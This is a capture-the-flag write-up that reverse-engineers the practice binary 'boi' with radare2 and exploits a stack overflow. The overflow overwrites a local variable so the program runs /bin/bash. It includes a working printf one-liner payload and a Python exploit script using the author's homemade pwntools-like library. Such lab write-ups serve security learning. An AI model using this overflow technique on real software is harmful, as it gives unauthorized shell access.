# Stack Overflow Basics

 * **Category:** pwn
 * **Techniques:** stack buffer overflow

## Overview :

 Let's execute `file boi`. Output:
 ```
 boi: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=1537584f3b2381e1b575a67cba5fbb87878f9711, not stripped
 ```
 The file is an ELF file, meaning an executable and linkable format file, meaning a binary file that contain instructions that will be executed by the CPU, the program is meant for x86_64 (64 bits) systems. The linker is a dynamically one, meaning that during compilation the program leaves placeholders instead of the actual addresses for some data and when the program is then loaded into memory the dynamically linker relocate them by using relocation sections. The program is not stripped, meaning that the symbol table is intact.

 Let's execute `pwn checksec boi`. Output:
 ```
 Arch:       amd64-64-little
 RELRO:      Partial RELRO
 Stack:      Canary found
 NX:         NX enabled
 PIE:        No PIE (0x400000)
 Stripped:   No
 ```
 Executing the program: 
 ```
 ◎ ./boi    
Are you a big boiiiii??
YES BABY
Sat Dec 26 18:27:12 CET 2026
 ```
* **Environment:** Arch Linux (WSL2) x86_64 GNU/Linux

## Reverse Engineering, Vulnerability : Core functionality and exact bug

Let's analyze the program with radare2:

- `r2 -d -A boi` -> Debugging mode (create a virtual process for the program) + A -> radare2 will analyse the program structure and allow for example for exexecuting `pdf`

- `s main; pdf` -> seek main (moves there) + print disassembly function\
Output:
```
            ; DATA XREF from entry0 @ 0x40054d(r)
┌ 159: int main (int argc, char **argv);
│ `- args(rdi, rsi) vars(8:sp[0x10..0x48])
│           0x00400641      55             push rbp
│           0x00400642      4889e5         mov rbp, rsp
│           0x00400645      4883ec40       sub rsp, 0x40
│           0x00400649      897dcc         mov dword [var_34h], edi    ; argc
│           0x0040064c      488975c0       mov qword [var_40h], rsi    ; argv
│           0x00400650      64488b0425..   mov rax, qword fs:[0x28]
│           0x00400659      488945f8       mov qword [var_8h], rax
│           0x0040065d      31c0           xor eax, eax
│           0x0040065f      48c745d000..   mov qword [var_30h], 0
│           0x00400667      48c745d800..   mov qword [var_28h], 0
│           0x0040066f      48c745e000..   mov qword [var_20h], 0
│           0x00400677      c745e80000..   mov dword [var_18h], 0
│           0x0040067e      c745e4efbe..   mov dword [var_1ch], 0xdeadbeef
│           0x00400685      bf64074000     mov edi, str.Are_you_a_big_boiiiii__ ; 0x400764 ; "Are you a big boiiiii??"
│           0x0040068a      e841feffff     call sym.imp.puts           ; int puts(const char *s)
│           0x0040068f      488d45d0       lea rax, [var_30h]
│           0x00400693      ba18000000     mov edx, 0x18               ; 24
│           0x00400698      4889c6         mov rsi, rax
│           0x0040069b      bf00000000     mov edi, 0
│           0x004006a0      e85bfeffff     call sym.imp.read           ; ssize_t read(int fildes, void *buf, size_t nbyte)
│           0x004006a5      8b45e4         mov eax, dword [var_1ch]
│           0x004006a8      3deebaf3ca     cmp eax, 0xcaf3baee
│       ┌─< 0x004006ad      750c           jne 0x4006bb
│       │   0x004006af      bf7c074000     mov edi, str._bin_bash      ; 0x40077c ; "/bin/bash"
│       │   0x004006b4      e86dffffff     call sym.run_cmd
│      ┌──< 0x004006b9      eb0a           jmp 0x4006c5
│      │└─> 0x004006bb      bf86074000     mov edi, str._bin_date      ; 0x400786 ; "/bin/date"
│      │    0x004006c0      e861ffffff     call sym.run_cmd
│      │    ; CODE XREF from main @ 0x4006b9(x)
│      └──> 0x004006c5      b800000000     mov eax, 0
│           0x004006ca      488b4df8       mov rcx, qword [var_8h]
│           0x004006ce      6448330c25..   xor rcx, qword fs:[0x28]
│       ┌─< 0x004006d7      7405           je 0x4006de
│       │   0x004006d9      e802feffff     call sym.imp.__stack_chk_fail ; void stack_chk_fail(void)
│       └─> 0x004006de      c9             leave
└           0x004006df      c3             ret
```
### Important sections

**First section**

```
            0x004006a5      8b45e4         mov eax, dword [var_1ch]
│           0x004006a8      3deebaf3ca     cmp eax, 0xcaf3baee
│       ┌─< 0x004006ad      750c           jne 0x4006bb
│       │   0x004006af      bf7c074000     mov edi, str._bin_bash 
```

4Bytes are moved from var_1ch (rbp - 0x1c, 0x1c is 28 in decimal) into eax.
eax is then compared with the value 0xcaf3baee (which is 'îºóÊ' in expanded ascii, little endian system), but we cannot just print those values because they belong to the expanded ascii, where values are represented with multiple bytes.

Our 0x18 (24) sized input is stored in memory starting from `var_30h` (which is rbp - 0x30, meaning rbp - 48).

The value that is compared with eax, and ensures the triggering of a `/bin/bash` command, is 4 Bytes long, and in ascii is 'îºóÊ' and is stored in memory starting from `var_1ch` (rbp - 0x1c, meaning rbp - 28).

48 - 28 = 20

We need just to give as input data that is 24 Bytes long, where the first 20 Bytes can be anything but the last 4 Bytes must be 0xcaf3baee, but we cannot just write it in the terminal.

## Exploitation Strategy

We can execute this in the terminal:
(printf "AAAAAAAAAAAAAAAAAAAA\xee\xba\xf3\xca"; cat) | ./boi

`\x` : allows to give as input the literal hex values.
`cat` : After the `printf` command `cat` is then ran. It waits for input and return that on stdout. Without encountering EOF (if you press Ctrl+d) it doesn't stop.

FINALLY: I managed to implement some pwntools features into my own mypwn (pwntools wannabe clone). It sucks for now, but i can already do this :
```python
from mypwn import *

p = Process("./boi")
payload = b"A"*20 + p32(0xcaf3baee)
p.send(payload)

p.interactive()
```
Every function and class was written by me. And it worked! Doing this in python was quite complex, considering this was my first project. I had to deal with several Exceptions and keep trying, but it's always fun writing your own tools!

## Exploit script
## Flag
I think the main goal here was just triggering `/bin/bash` execution.
